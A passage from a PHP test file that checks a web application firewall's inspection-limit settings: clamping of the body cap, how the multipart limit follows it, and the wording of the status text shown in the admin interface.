t_ok(strpos($txt, 'about a second') === false, 'no "about a second" claim: the measured worst case is up to two seconds (#76)');
t_contains($txt, 'millions of empty fields', 'and the one shape past two seconds -- ModSecurity\'s own split of ten million empty fields -- is named');
t_contains($txt, 'unchecked', 'and that the rest is not checked, rather than letting the operator assume all of it is');

// ── Settings, clamped ──────────────────────────────────────────────────────
Database::setSetting('waf_body_cap', '1');
t_eq(8192, WAFInstaller::inspectionLimits()['body'], 'the cap cannot be set low enough to switch inspection off');
Database::setSetting('waf_body_cap', '65536');
Database::setSetting('waf_multipart_text_cap', '16384');
$l = WAFInstaller::inspectionLimits();
t_eq(65536, $l['body'], 'an operator can raise the body cap');
t_eq(65536, $l['multipart_text'], 'and the no-files limit follows it up, or a capped form body would hit it and be refused');
Database::setSetting('waf_body_cap', '16384');
Database::setSetting('waf_multipart_text_cap', '10485760');

$js = (string) file_get_contents($ctx['repo'] . '/frontend/js/app.js');
t_contains(t_fn_body($js, 'loadWafEngine'), 'd.inspection.text', 'the WAF card shows the inspection text');

WAFInstaller::setRunner(null);
WAFInstaller::setConfDir(null);
WAFInstaller::setIncludeDir(null);
